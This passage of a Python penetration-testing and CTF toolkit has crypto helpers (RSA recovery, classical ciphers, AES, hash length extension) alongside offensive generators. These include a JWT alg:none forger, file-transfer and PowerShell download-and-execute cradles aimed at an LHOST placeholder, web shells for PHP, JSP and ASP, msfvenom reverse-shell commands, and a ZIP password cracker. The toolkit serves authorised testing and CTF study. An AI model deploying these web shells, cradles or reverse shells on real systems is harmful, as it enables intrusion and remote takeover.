        out.update(method="factored", p=str(p), q=str(q), d=str(d))
    else:
        d = _wiener(N, E)
        if not d:
            return _ok(method="failed", recovered=False,
                       note=f"could not factor a {N.bit_length()}-bit modulus in {budget}s and Wiener found no small d",
                       **out)
        out.update(method="wiener", d=str(d), recovered=True)
    if c:
        try:
            C = _int(c)
            m = pow(C, int(out["d"]), N)
            raw = m.to_bytes((m.bit_length() + 7) // 8, "big")
            out["decrypted_int"] = str(m)
            out["decrypted_text"] = raw.decode("utf-8", "replace")
        except Exception as ex:
            out["decrypt_error"] = str(ex)
    out["recovered"] = True
    return _ok(**out)


# ===========================================================================
# PACK 4 — CTF crypto & decoding
# ===========================================================================
def _printable_ratio(s: str) -> float:
    if not s:
        return 0.0
    ok = sum(1 for ch in s if 32 <= ord(ch) < 127 or ch in "\r\n\t")
    return ok / len(s)


def magic_decode(text: str, max_depth: int = 4) -> dict:
    """Recursively auto-decode (base64/base32/hex/url/rot13), CyberChef-'magic' style.
    Returns the most-readable chains found."""
    start = (text or "").strip()
    if not start:
        return _err("input required")
    enc_set = set(string.ascii_letters + string.digits + "+/=_-")
    results = []
    seen = {start}
    # (current_text, chain_of_ops). ROT13 is left out on purpose: it never fails and
    # always looks "printable", so it buries real decodes — it lives in the cipher tools.
    frontier = [(start, [])]
    for _ in range(max_depth):
        nxt = []
        for cur, chain in frontier:
            for scheme in ("base64", "base32", "hex", "url"):
                d = decode(cur, scheme)
                if not d.get("ok"):
                    continue
                res = d["result"]
                if not res or res == cur or res in seen:
                    continue
                seen.add(res)
                ratio = _printable_ratio(res)
                if ratio < 0.85:
                    continue
                # Score: reward real text (letters, broken out of the base64 alphabet),
                # penalise still-encoded blobs and tiny junk decodes.
                st = res.strip()
                letters_frac = sum(c.isalpha() for c in st) / max(1, len(st))
                still = bool(st) and all(c in enc_set for c in st)
                score = ratio + letters_frac - (0.6 if still else 0.0) - (0.6 if len(st) < 4 else 0.0)
                newchain = chain + [scheme]
                results.append({"chain": " -> ".join(newchain), "text": res,
                                "readable": round(ratio, 2), "_s": score})
                nxt.append((res, newchain))
        frontier = nxt
        if not frontier:
            break
    results.sort(key=lambda r: (-r["_s"], len(r["chain"])))
    out = [{"chain": r["chain"], "text": r["text"], "readable": r["readable"]} for r in results[:12]]
    return _ok(input=start, candidates=out, count=len(results))


def freq_analysis(text: str) -> dict:
    """Letter-frequency counts + a best-guess Caesar shift (align the top letter to 'e')."""
    t = text or ""
    letters = [ch.lower() for ch in t if ch.isalpha() and ord(ch) < 128]
    if not letters:
        return _err("no ASCII letters to analyse")
    counts = {}
    for ch in letters:
        counts[ch] = counts.get(ch, 0) + 1
    n = len(letters)
    freq = sorted(({"letter": k, "count": v, "pct": round(100 * v / n, 1)}
                   for k, v in counts.items()), key=lambda x: -x["count"])
    top = freq[0]["letter"]
    guess_shift = (ord(top) - ord("e")) % 26
    guessed = "".join(
        chr((ord(c) - base - guess_shift) % 26 + base) if c.isalpha() else c
        for c, base in ((c, 65 if c.isupper() else 97) for c in t))
    return _ok(letters=n, frequencies=freq, top_letter=top,
               caesar_shift_guess=guess_shift, caesar_plaintext_guess=guessed)


def vigenere(text: str, key: str, mode: str = "decode") -> dict:
    """Vigenère cipher encode/decode with an alphabetic key."""
    key = re.sub(r"[^A-Za-z]", "", key or "")
    if not key:
        return _err("alphabetic key required")
    sign = -1 if (mode or "decode").lower().startswith("d") else 1
    out, ki = [], 0
    for ch in (text or ""):
        if ch.isalpha():
            base = 65 if ch.isupper() else 97
            k = ord(key[ki % len(key)].lower()) - 97
            out.append(chr((ord(ch) - base + sign * k) % 26 + base))
            ki += 1
        else:
            out.append(ch)
    return _ok(mode="decode" if sign < 0 else "encode", result="".join(out))


def railfence(text: str, rails: int = 3, mode: str = "decode") -> dict:
    """Rail-fence (zigzag) transposition cipher encode/decode."""
    try:
        r = int(rails)
    except Exception:
        return _err("rails must be an integer")
    t = text or ""
    if r < 2 or not t:
        return _err("need rails>=2 and some text")
    # zigzag rail index for each position
    pattern, row, step = [], 0, 1
    for _ in range(len(t)):
        pattern.append(row)
        if row == 0:
            step = 1
        elif row == r - 1:
            step = -1
        row += step
    if (mode or "decode").lower().startswith("e"):
        buckets = [""] * r
        for ch, rw in zip(t, pattern):
            buckets[rw] += ch
        return _ok(mode="encode", result="".join(buckets))
    # decode: fill rails by count, then read in zigzag order
    counts = [pattern.count(i) for i in range(r)]
    rails_txt, idx = [], 0
    for cnt in counts:
        rails_txt.append(list(t[idx:idx + cnt]))
        idx += cnt
    pos = [0] * r
    out = []
    for rw in pattern:
        out.append(rails_txt[rw][pos[rw]])
        pos[rw] += 1
    return _ok(mode="decode", result="".join(out))


# ===========================================================================
# More encodings (wired into encode()/decode()): base58, base62, rot47
# ===========================================================================
_B58 = "123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz"
_B62 = "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz"


def _b58encode(b: bytes) -> str:
    n = int.from_bytes(b, "big")
    s = ""
    while n > 0:
        n, r = divmod(n, 58)
        s = _B58[r] + s
    return "1" * (len(b) - len(b.lstrip(b"\x00"))) + s


def _b58decode(s: str) -> bytes:
    n = 0
    for ch in s.strip():
        n = n * 58 + _B58.index(ch)
    body = n.to_bytes((n.bit_length() + 7) // 8, "big") if n else b""
    return b"\x00" * (len(s.strip()) - len(s.strip().lstrip("1"))) + body


def _b62encode(b: bytes) -> str:
    n = int.from_bytes(b, "big")
    s = ""
    while n > 0:
        n, r = divmod(n, 62)
        s = _B62[r] + s
    return s or "0"


def _b62decode(s: str) -> bytes:
    n = 0
    for ch in s.strip():
        n = n * 62 + _B62.index(ch)
    return n.to_bytes((n.bit_length() + 7) // 8, "big") if n else b""


def _rot47(t: str) -> str:
    return "".join(chr(33 + (ord(c) - 33 + 47) % 94) if 33 <= ord(c) <= 126 else c for c in t)


# ===========================================================================
# PACK 2 — Offensive web
# ===========================================================================
def jwt_forge(payload: str, alg: str = "none", secret: str = "") -> dict:
    """Mint a JWT: alg:none (unsigned) or HS256/384/512 signed with a known secret.
    For authorised testing of your own apps / CTF."""
    claims = payload or "{}"
    try:
        obj = json.loads(claims) if claims.strip().startswith("{") else {"sub": claims}
    except Exception as e:
        return _err(f"payload must be JSON: {e}")

    def b64(d):
        return base64.urlsafe_b64encode(json.dumps(d, separators=(",", ":")).encode()).decode().rstrip("=")

    au = (alg or "none").upper()
    header = {"alg": "none" if au == "NONE" else au, "typ": "JWT"}
    h, p = b64(header), b64(obj)
    if au == "NONE":
        return _ok(token=f"{h}.{p}.", alg="none",
                   note="unsigned — works where the server honours alg:none")
    hmap = {"HS256": "sha256", "HS384": "sha384", "HS512": "sha512"}
    if au not in hmap:
        return _err("alg must be none, HS256, HS384 or HS512")
    if not secret:
        return _err("secret required to sign an HS* token")
    sig = base64.urlsafe_b64encode(
        hmac.new(secret.encode(), f"{h}.{p}".encode(), hmap[au]).digest()).decode().rstrip("=")
    return _ok(token=f"{h}.{p}.{sig}", alg=au, signed_with=secret)


def cors_check(url: str, origin: str = "") -> dict:
    """Send a cross-origin request and flag CORS misconfigurations."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "https://" + url
    test = origin or "https://evil.example.com"
    try:
        try:
            r = _open_url("GET", url, {"Origin": test, "User-Agent": "Mozilla/5.0"}, None, HTTP_TIMEOUT)
        except urllib.error.HTTPError as he:
            r = he
        h = {k.lower(): v for k, v in r.headers.items()}
        acao, acac = h.get("access-control-allow-origin"), h.get("access-control-allow-credentials")
        findings = []
        if acao == "*":
            findings.append("ACAO '*' — open, but credentials can't be used with it.")
        if acao == test:
            findings.append("ACAO reflects an arbitrary Origin — misconfiguration.")
        if (acac or "").lower() == "true" and acao == test:
            findings.append("CRITICAL: reflects Origin AND allows credentials — account takeover risk.")
        return _ok(url=url, sent_origin=test, acao=acao, acac=acac,
                   findings=findings or ["no obvious CORS misconfiguration"])
    except Exception as e:
        return _err(e)


_TECH_SIGS = [
    ("nginx", "server", r"nginx"), ("Apache", "server", r"apache"),
    ("IIS", "server", r"iis|microsoft-iis"), ("PHP", "header", r"php"),
    ("ASP.NET", "header", r"asp\.net|x-aspnet"), ("Express", "header", r"express"),
    ("WordPress", "body", r"wp-content|wp-includes"), ("Drupal", "body", r"drupal"),
    ("Joomla", "body", r"joomla"), ("Laravel", "cookie", r"laravel_session"),
    ("Django", "cookie", r"csrftoken|sessionid"), ("Flask", "cookie", r"\bsession="),
    ("Tomcat", "header", r"coyote|tomcat"), ("Cloudflare", "header", r"cloudflare|cf-ray"),
    ("React/Next", "body", r"__next|react"), ("jQuery", "body", r"jquery"),
    ("Vue", "body", r"vue(\.min)?\.js|data-v-"),
]


def tech_fingerprint(url: str) -> dict:
    """Guess the server/framework stack from headers, cookies and body markers."""
    if not url:
        return _err("url required")
    if not re.match(r"https?://", url):
        url = "https://" + url
    try:
        try:
            r = _open_url("GET", url, {"User-Agent": "Mozilla/5.0"}, None, HTTP_TIMEOUT)
        except urllib.error.HTTPError as he:
            r = he
        hdrs = {k.lower(): v for k, v in r.headers.items()}
        body = r.read(HTTP_MAX_BYTES).decode("utf-8", "replace")
        setc = " ".join(r.headers.get_all("set-cookie") or [])
        hdrblob = " ".join(f"{k}: {v}" for k, v in hdrs.items())
        found = []
        for name, where, rx in _TECH_SIGS:
            hay = (hdrs.get("server", "") if where == "server"
                   else hdrblob if where == "header" else setc if where == "cookie" else body)
            if re.search(rx, hay, re.I):
                found.append(name)
        return _ok(url=url, server=hdrs.get("server", ""), powered_by=hdrs.get("x-powered-by", ""),
                   technologies=sorted(set(found)) or ["(nothing matched)"])
    except Exception as e:
        return _err(e)


def whois_lookup(query: str) -> dict:
    """WHOIS over port 43 (domain via IANA referral, IP via ARIN). Needs internet."""
    q = (query or "").strip()
    if not q:
        return _err("domain or IP required")

    def ask(server, request):
        with socket.create_connection((server, 43), timeout=10) as s:
            s.sendall((request + "\r\n").encode())
            data = b""
            while len(data) < 120000:
                chunk = s.recv(4096)
                if not chunk:
                    break
                data += chunk
        return data.decode("utf-8", "replace")

    try:
        if _is_ip(q):
            return _ok(query=q, server="whois.arin.net", result=ask("whois.arin.net", "n + " + q)[:9000])
        iana = ask("whois.iana.org", q)
        m = re.search(r"refer:\s*(\S+)", iana)
        server = m.group(1) if m else "whois.verisign-grs.com"
        return _ok(query=q, server=server, result=ask(server, q)[:9000])
    except Exception as e:
        return _err(e)


# ===========================================================================
# PACK 3 — Transfer & shells
# ===========================================================================
def transfer_cheatsheet(lhost: str = "LHOST", lport: int = 80) -> dict:
    ip = (lhost or "LHOST").strip() or "LHOST"
    p = int(lport) if str(lport).isdigit() else 80
    return _ok(lhost=ip, lport=p, linux={
        "python server (on YOU)": f"python3 -m http.server {p}",
        "wget": f"wget http://{ip}:{p}/file -O /tmp/file",
        "curl": f"curl http://{ip}:{p}/file -o /tmp/file",
        "/dev/tcp": f"cat < /dev/tcp/{ip}/{p} > file",
        "nc": f"# receiver: nc -lvnp {p} > file   # sender: nc {ip} {p} < file",
        "base64 paste": "base64 -w0 file   # then on target: echo <b64> | base64 -d > file",
        "scp": f"scp file user@{ip}:/tmp/",
    }, windows={
        "certutil": f"certutil -urlcache -f http://{ip}:{p}/file file",
        "powershell iwr": f"powershell -c \"iwr http://{ip}:{p}/file -o file\"",
        "powershell webclient": f"powershell -c \"(New-Object Net.WebClient).DownloadFile('http://{ip}:{p}/file','C:\\\\Windows\\\\Temp\\\\file')\"",
        "smb (impacket on YOU)": f"# you: smbserver.py share . -smb2support   # target: copy \\\\{ip}\\share\\file .",
        "bitsadmin": f"bitsadmin /transfer j http://{ip}:{p}/file %cd%\\file",
    })


def download_cradles(url: str = "http://LHOST/x.ps1") -> dict:
    u = url or "http://LHOST/x.ps1"
    return _ok(url=u, cradles={
        "iex webclient": f"IEX(New-Object Net.WebClient).DownloadString('{u}')",
        "iex iwr": f"IEX(iwr '{u}' -UseBasicParsing)",
        "invoke-restmethod": f"IEX(irm '{u}')",
        "download + run": f"$p=\"$env:TEMP\\x.exe\";(New-Object Net.WebClient).DownloadFile('{u}',$p);Start-Process $p",
        "encoded": "powershell -nop -w hidden -enc <base64-UTF16LE of the IEX line>",
    })


_WEBSHELLS = {
    "php": "<?php system($_GET['cmd']); ?>",
    "php-eval": "<?php eval(base64_decode($_REQUEST['c'])); ?>",
    "jsp": "<% Runtime.getRuntime().exec(request.getParameter(\"cmd\")); %>",
    "asp": "<% eval request(\"cmd\") %>",
    "aspx": "<%@ Page Language=\"C#\"%><% System.Diagnostics.Process.Start(\"cmd.exe\",\"/c \"+Request[\"cmd\"]); %>",
}


def webshells(kind: str = "") -> dict:
    k = (kind or "").lower()
    if not k:
        return _ok(kinds=sorted(_WEBSHELLS))
    if k not in _WEBSHELLS:
        return _err(f"unknown '{k}'. Options: {', '.join(sorted(_WEBSHELLS))}")
    return _ok(kind=k, shell=_WEBSHELLS[k])


def msfvenom(lhost: str = "LHOST", lport: int = 4444) -> dict:
    ip = (lhost or "LHOST").strip() or "LHOST"
    p = int(lport) if str(lport).isdigit() else 4444
    return _ok(lhost=ip, lport=p, commands={
        "windows x64 meterpreter (exe)": f"msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST={ip} LPORT={p} -f exe -o shell.exe",
        "windows x86 shell (exe)": f"msfvenom -p windows/shell_reverse_tcp LHOST={ip} LPORT={p} -f exe -o shell.exe",
        "linux x64 shell (elf)": f"msfvenom -p linux/x64/shell_reverse_tcp LHOST={ip} LPORT={p} -f elf -o shell.elf",
        "php": f"msfvenom -p php/reverse_php LHOST={ip} LPORT={p} -f raw -o shell.php",
        "asp": f"msfvenom -p windows/shell_reverse_tcp LHOST={ip} LPORT={p} -f asp -o shell.asp",
        "war (java/jsp)": f"msfvenom -p java/jsp_shell_reverse_tcp LHOST={ip} LPORT={p} -f war -o shell.war",
        "python": f"msfvenom -p cmd/unix/reverse_python LHOST={ip} LPORT={p} -f raw",
    })


# ===========================================================================
# PACK 4 — CTF forensics / binary
# ===========================================================================
_MAGIC = [
    ("89504e47", "PNG image"), ("ffd8ff", "JPEG image"), ("47494638", "GIF image"),
    ("25504446", "PDF"), ("504b0304", "ZIP / Office / JAR / APK"), ("504b0506", "ZIP (empty)"),
    ("52617221", "RAR"), ("1f8b", "GZIP"), ("425a68", "BZIP2"), ("377abcaf271c", "7-Zip"),
    ("7f454c46", "ELF binary"), ("4d5a", "Windows PE / EXE / DLL"), ("cafebabe", "Java class"),
    ("d0cf11e0", "MS Office (legacy OLE)"), ("3c3f786d6c", "XML"), ("53514c697465", "SQLite DB"),
    ("4f676753", "OGG"), ("664c6143", "FLAC"), ("49443303", "MP3 (ID3)"), ("1a45dfa3", "Matroska / WebM"),
    ("2321", "Script (shebang #!)"), ("255044462d", "PDF"),
]


def _to_bytes(data: str, encoding: str) -> bytes:
    enc = (encoding or "text").lower()
    if enc == "hex":
        return bytes.fromhex(re.sub(r"[^0-9a-fA-F]", "", data or ""))
    if enc == "base64":
        return base64.b64decode(_b64url_pad((data or "").strip()))
    return (data or "").encode("utf-8", "replace")


def file_identify(data: str, encoding: str = "hex") -> dict:
    """Identify a file type from its header (magic) bytes."""
    try:
        b = _to_bytes(data, encoding)
    except Exception as e:
        return _err(e)
    hx = b[:16].hex()
    return _ok(header_hex=hx, filetypes=[t for pre, t in _MAGIC if hx.startswith(pre)] or ["unknown"])


def hexdump(data: str, encoding: str = "text", limit: int = 4096) -> dict:
    """Classic hexdump of input (as text, hex or base64) + file-type guess."""
    try:
        b = _to_bytes(data, encoding)[:int(limit)]
    except Exception as e:
        return _err(e)
    lines = []
    for off in range(0, len(b), 16):
        chunk = b[off:off + 16]
        hexs = " ".join(f"{c:02x}" for c in chunk).ljust(47)
        asc = "".join(chr(c) if 32 <= c < 127 else "." for c in chunk)
        lines.append(f"{off:08x}  {hexs}  {asc}")
    fid = [t for pre, t in _MAGIC if b[:16].hex().startswith(pre)]
    return _ok(bytes=len(b), filetype=(fid[0] if fid else "unknown"), hexdump="\n".join(lines))


def strings_extract(data: str, encoding: str = "hex", min_len: int = 4) -> dict:
    """Pull printable ASCII and UTF-16LE strings out of a blob (like `strings`)."""
    try:
        b = _to_bytes(data, encoding)
    except Exception as e:
        return _err(e)
    n = max(1, int(min_len))
    out = [s.decode("ascii", "replace") for s in re.findall(rb"[\x20-\x7e]{%d,}" % n, b)]
    out += [s.decode("utf-16-le", "replace") for s in re.findall(rb"(?:[\x20-\x7e]\x00){%d,}" % n, b)]
    return _ok(count=len(out), strings=out[:500])


def zip_crack(path: str, wordlist_path: str = "", max_words: int = 2_000_000) -> dict:
    """Crack a password-protected ZIP (stdlib ZipCrypto only; not AES zips)."""
    import zipfile
    p = (path or "").strip().strip('"')
    if not p:
        return _err("path to a .zip file required")
    try:
        zf = zipfile.ZipFile(p)
    except Exception as e:
        return _err(f"cannot open zip: {e}")
    enc = [i for i in zf.infolist() if i.flag_bits & 0x1]
    if not enc:
        return _ok(found=False, note="this zip is not password-protected")
    target = enc[0]
    words = _load_wordlist(wordlist_path, _COMMON_PW, max_words)
    for i, w in enumerate(words):
        try:
            zf.open(target, pwd=w.encode()).read(1)
            return _ok(found=True, password=w, tried=i + 1)
        except Exception:
            continue
    return _ok(found=False, tried=len(words),
               note="not found (stdlib supports legacy ZipCrypto only, not AES zips). Try a bigger wordlist.")


def xor_brute(data: str, encoding: str = "hex") -> dict:
    """Try all 256 single-byte XOR keys and rank the most printable results."""
    try:
        b = _to_bytes(data, encoding)
    except Exception as e:
        return _err(e)
    if not b:
        return _err("no data")
    out = []
    common = b" etaoinshrdlucmfgwypbvk"  # space + frequent English letters
    for k in range(256):
        dec = bytes(c ^ k for c in b)
        pr = sum(1 for c in dec if 32 <= c < 127 or c in (9, 10, 13)) / len(dec)
        if pr < 0.85:
            continue
        eng = sum(1 for c in dec.lower() if c in common) / len(dec)  # "englishness"
        out.append({"key": k, "key_char": chr(k) if 32 <= k < 127 else f"0x{k:02x}",
                    "text": dec.decode("latin-1"), "score": round(pr + eng, 3)})
    out.sort(key=lambda r: -r["score"])
    return _ok(candidates=out[:20], tried=256)


# ===========================================================================
# PACK 5a — Cisco type-7, CRT, modular inverse
# ===========================================================================
_C7_KEY = [0x64, 0x73, 0x66, 0x64, 0x3b, 0x6b, 0x66, 0x6f, 0x41, 0x2c, 0x2e, 0x69, 0x79, 0x65,
           0x77, 0x72, 0x6b, 0x6c, 0x64, 0x4a, 0x4b, 0x44, 0x48, 0x53, 0x55, 0x42, 0x73, 0x67,
           0x76, 0x63, 0x61, 0x36, 0x39, 0x38, 0x33, 0x34, 0x6e, 0x63, 0x78, 0x76, 0x39, 0x38,
           0x37, 0x33, 0x32, 0x35, 0x34, 0x6b, 0x3b, 0x66, 0x67, 0x38, 0x37]


def cisco_type7(value: str, mode: str = "decode") -> dict:
    """Decode (or encode) a Cisco type-7 'password 7 ...' string — reversible XOR."""
    v = (value or "").strip()
    if not v:
        return _err("value required")
    if (mode or "decode").lower().startswith("d"):
        try:
            salt = int(v[:2])
            out = "".join(chr(int(v[i:i + 2], 16) ^ _C7_KEY[(salt + (i - 2) // 2) % len(_C7_KEY)])
                          for i in range(2, len(v), 2))
            return _ok(mode="decode", result=out)
        except Exception as e:
            return _err(f"bad type-7 string: {e}")
    salt = 2
    out = "%02d" % salt + "".join("%02X" % (ord(ch) ^ _C7_KEY[(salt + i) % len(_C7_KEY)])
                                  for i, ch in enumerate(v))
    return _ok(mode="encode", result=out)


def crt(remainders: str, moduli: str) -> dict:
    """Chinese Remainder Theorem: solve x ≡ r_i (mod m_i) for coprime moduli."""
    try:
        rs = [int(x) for x in re.split(r"[,\s]+", (remainders or "").strip()) if x]
        ms = [int(x) for x in re.split(r"[,\s]+", (moduli or "").strip()) if x]
    except Exception as e:
        return _err(f"integers only: {e}")
    if not rs or len(rs) != len(ms):
        return _err("give equal, non-empty lists of remainders and moduli")
    M = 1
    for m in ms:
        M *= m
    x = 0
    for r, m in zip(rs, ms):
        Mi = M // m
        try:
            x = (x + r * Mi * pow(Mi, -1, m)) % M
        except Exception:
            return _err("moduli must be pairwise coprime")
    return _ok(x=str(x), modulus=str(M))


def mod_inverse(a: str, m: str) -> dict:
    """Modular inverse a^-1 mod m."""
    try:
        return _ok(a=str(int(a)), m=str(int(m)), inverse=str(pow(int(a), -1, int(m))))
    except Exception as e:
        return _err(f"no inverse: {e}")


# ===========================================================================
# PACK 5b — Hash length-extension (pure MD5 / SHA-1 / SHA-256, resumable)
# ===========================================================================
_M32 = 0xFFFFFFFF
_MD5_S = [7, 12, 17, 22] * 4 + [5, 9, 14, 20] * 4 + [4, 11, 16, 23] * 4 + [6, 10, 15, 21] * 4
_MD5_K = [int(abs(math.sin(i + 1)) * 2 ** 32) & _M32 for i in range(64)]


def _md5_compress(state, block):
    a, b, c, d = state
    M = struct.unpack("<16I", block)
    A, B, C, D = a, b, c, d
    for i in range(64):
        if i < 16:
            f = (B & C) | ((~B & _M32) & D); g = i
        elif i < 32:
            f = (D & B) | ((~D & _M32) & C); g = (5 * i + 1) % 16
        elif i < 48:
            f = B ^ C ^ D; g = (3 * i + 5) % 16
        else:
            f = C ^ (B | (~D & _M32)); g = (7 * i) % 16
        f = (f + A + _MD5_K[i] + M[g]) & _M32
        A, D, C = D, C, B
        s = _MD5_S[i]
        B = (B + (((f << s) | (f >> (32 - s))) & _M32)) & _M32
    return [(a + A) & _M32, (b + B) & _M32, (c + C) & _M32, (d + D) & _M32]


def _sha1_compress(state, block):
    h = list(state)
    w = list(struct.unpack(">16I", block))
    for i in range(16, 80):
        v = w[i - 3] ^ w[i - 8] ^ w[i - 14] ^ w[i - 16]
        w.append(((v << 1) | (v >> 31)) & _M32)
    a, b, c, d, e = h
    for i in range(80):
        if i < 20:
            f = (b & c) | ((~b & _M32) & d); k = 0x5A827999
        elif i < 40:
            f = b ^ c ^ d; k = 0x6ED9EBA1
        elif i < 60:
            f = (b & c) | (b & d) | (c & d); k = 0x8F1BBCDC
        else:
            f = b ^ c ^ d; k = 0xCA62C1D6
        t = ((((a << 5) | (a >> 27)) & _M32) + f + e + k + w[i]) & _M32
        e, d, c, b, a = d, c, ((b << 30) | (b >> 2)) & _M32, a, t
    return [(x + y) & _M32 for x, y in zip(state, [a, b, c, d, e])]


_SHA256_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2]


def _rotr(x, n):
    return ((x >> n) | (x << (32 - n))) & _M32


def _sha256_compress(state, block):
    w = list(struct.unpack(">16I", block))
    for i in range(16, 64):
        s0 = _rotr(w[i - 15], 7) ^ _rotr(w[i - 15], 18) ^ (w[i - 15] >> 3)
        s1 = _rotr(w[i - 2], 17) ^ _rotr(w[i - 2], 19) ^ (w[i - 2] >> 10)
        w.append((w[i - 16] + s0 + w[i - 7] + s1) & _M32)
    a, b, c, d, e, f, g, h = state
    for i in range(64):
        S1 = _rotr(e, 6) ^ _rotr(e, 11) ^ _rotr(e, 25)
        ch = (e & f) ^ ((~e & _M32) & g)
        t1 = (h + S1 + ch + _SHA256_K[i] + w[i]) & _M32
        S0 = _rotr(a, 2) ^ _rotr(a, 13) ^ _rotr(a, 22)
        maj = (a & b) ^ (a & c) ^ (b & c)
        t2 = (S0 + maj) & _M32
        h, g, f, e, d, c, b, a = g, f, e, (d + t1) & _M32, c, b, a, (t1 + t2) & _M32
    return [(x + y) & _M32 for x, y in zip(state, [a, b, c, d, e, f, g, h])]


def _mdpad(msglen, little):
    pad = b"\x80" + b"\x00" * ((56 - (msglen + 1)) % 64)
    return pad + struct.pack(("<" if little else ">") + "Q", (msglen * 8) & 0xFFFFFFFFFFFFFFFF)


def hash_extension(known_hash: str, orig_len, append_data: str, algo: str = "sha256") -> dict:
    """Hash length-extension: given H(secret||data), len(secret||data), and data to
    append, forge the bytes to append and the resulting hash — WITHOUT the secret."""
    algo = (algo or "sha256").lower()
    cfg = {"md5": (_md5_compress, 4, True), "sha1": (_sha1_compress, 5, False),
           "sha256": (_sha256_compress, 8, False)}.get(algo)
    if not cfg:
        return _err("algo must be md5, sha1 or sha256")
    compress, nwords, little = cfg
    try:
        orig_len = int(orig_len)
        dg = bytes.fromhex(known_hash.strip())
    except Exception as e:
        return _err(f"bad input: {e}")
    if len(dg) != nwords * 4:
        return _err(f"{algo} digest must be {nwords * 4} bytes ({nwords * 8} hex chars)")
    fmt = ("<" if little else ">") + "I"
    state = [struct.unpack(fmt, dg[i * 4:i * 4 + 4])[0] for i in range(nwords)]
    append = append_data.encode() if isinstance(append_data, str) else append_data
    glue = _mdpad(orig_len, little)
    new_prefix = orig_len + len(glue)
    msg = append + _mdpad(new_prefix + len(append), little)
    for off in range(0, len(msg), 64):
        state = compress(state, msg[off:off + 64])
    new_hex = "".join(struct.pack(fmt, s).hex() for s in state)
    return _ok(algo=algo, glue_hex=glue.hex(), append_hex=append.hex(),
               forged_suffix_hex=(glue + append).hex(), new_hash=new_hex,
               note="send (original data)+glue+append; the server will compute new_hash")


# ===========================================================================
# PACK 5c — Pure-Python AES (ECB / CBC, PKCS#7)
# ===========================================================================
def _aes_tables():
    sbox = [0] * 256
    p = q = 1
    while True:
        p = p ^ ((p << 1) & 0xFF) ^ (0x1B if p & 0x80 else 0)
        p &= 0xFF
        q ^= (q << 1) & 0xFF
        q ^= (q << 2) & 0xFF
        q ^= (q << 4) & 0xFF
        q &= 0xFF
        if q & 0x80:
            q ^= 0x09
        q &= 0xFF
        xf = q ^ ((q << 1) | (q >> 7)) ^ ((q << 2) | (q >> 6)) ^ ((q << 3) | (q >> 5)) ^ ((q << 4) | (q >> 4))
        sbox[p] = (xf ^ 0x63) & 0xFF
        if p == 1:
            break
    sbox[0] = 0x63
    inv = [0] * 256
    for i, v in enumerate(sbox):
        inv[v] = i
    return sbox, inv


_SBOX, _INVSBOX = _aes_tables()
_RCON = [0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36, 0x6C, 0xD8, 0xAB, 0x4D]


def _gmul(a, b):
    p = 0
    for _ in range(8):
        if b & 1:
            p ^= a
        hi = a & 0x80
        a = (a << 1) & 0xFF
        if hi:
            a ^= 0x1B
        b >>= 1
    return p & 0xFF


def _aes_key_expansion(key):
    Nk = len(key) // 4
    Nr = {4: 10, 6: 12, 8: 14}[Nk]
    w = [list(key[4 * i:4 * i + 4]) for i in range(Nk)]
    for i in range(Nk, 4 * (Nr + 1)):
        t = list(w[i - 1])
        if i % Nk == 0:
            t = t[1:] + t[:1]
            t = [_SBOX[b] for b in t]
            t[0] ^= _RCON[i // Nk - 1]
        elif Nk > 6 and i % Nk == 4:
            t = [_SBOX[b] for b in t]
        w.append([w[i - Nk][j] ^ t[j] for j in range(4)])
    return w, Nr


def _b2s(b):
    return [[b[r + 4 * c] for c in range(4)] for r in range(4)]


def _s2b(s):
    return bytes(s[r][c] for c in range(4) for r in range(4))


def _ark(s, w, rnd):
    for c in range(4):
        for r in range(4):
            s[r][c] ^= w[rnd * 4 + c][r]


def _mixcols(s, inv=False):
    for c in range(4):
        a = [s[r][c] for r in range(4)]
        if not inv:
            s[0][c] = _gmul(a[0], 2) ^ _gmul(a[1], 3) ^ a[2] ^ a[3]
            s[1][c] = a[0] ^ _gmul(a[1], 2) ^ _gmul(a[2], 3) ^ a[3]
            s[2][c] = a[0] ^ a[1] ^ _gmul(a[2], 2) ^ _gmul(a[3], 3)
            s[3][c] = _gmul(a[0], 3) ^ a[1] ^ a[2] ^ _gmul(a[3], 2)
        else:
            s[0][c] = _gmul(a[0], 14) ^ _gmul(a[1], 11) ^ _gmul(a[2], 13) ^ _gmul(a[3], 9)
            s[1][c] = _gmul(a[0], 9) ^ _gmul(a[1], 14) ^ _gmul(a[2], 11) ^ _gmul(a[3], 13)
            s[2][c] = _gmul(a[0], 13) ^ _gmul(a[1], 9) ^ _gmul(a[2], 14) ^ _gmul(a[3], 11)
            s[3][c] = _gmul(a[0], 11) ^ _gmul(a[1], 13) ^ _gmul(a[2], 9) ^ _gmul(a[3], 14)


def _aes_enc_block(block, w, Nr):
    s = _b2s(block)
    _ark(s, w, 0)
    for rnd in range(1, Nr):
        for r in range(4):
            for c in range(4):
                s[r][c] = _SBOX[s[r][c]]
        for r in range(1, 4):
            s[r] = s[r][r:] + s[r][:r]
        _mixcols(s)
        _ark(s, w, rnd)
    for r in range(4):
        for c in range(4):
            s[r][c] = _SBOX[s[r][c]]
    for r in range(1, 4):
        s[r] = s[r][r:] + s[r][:r]
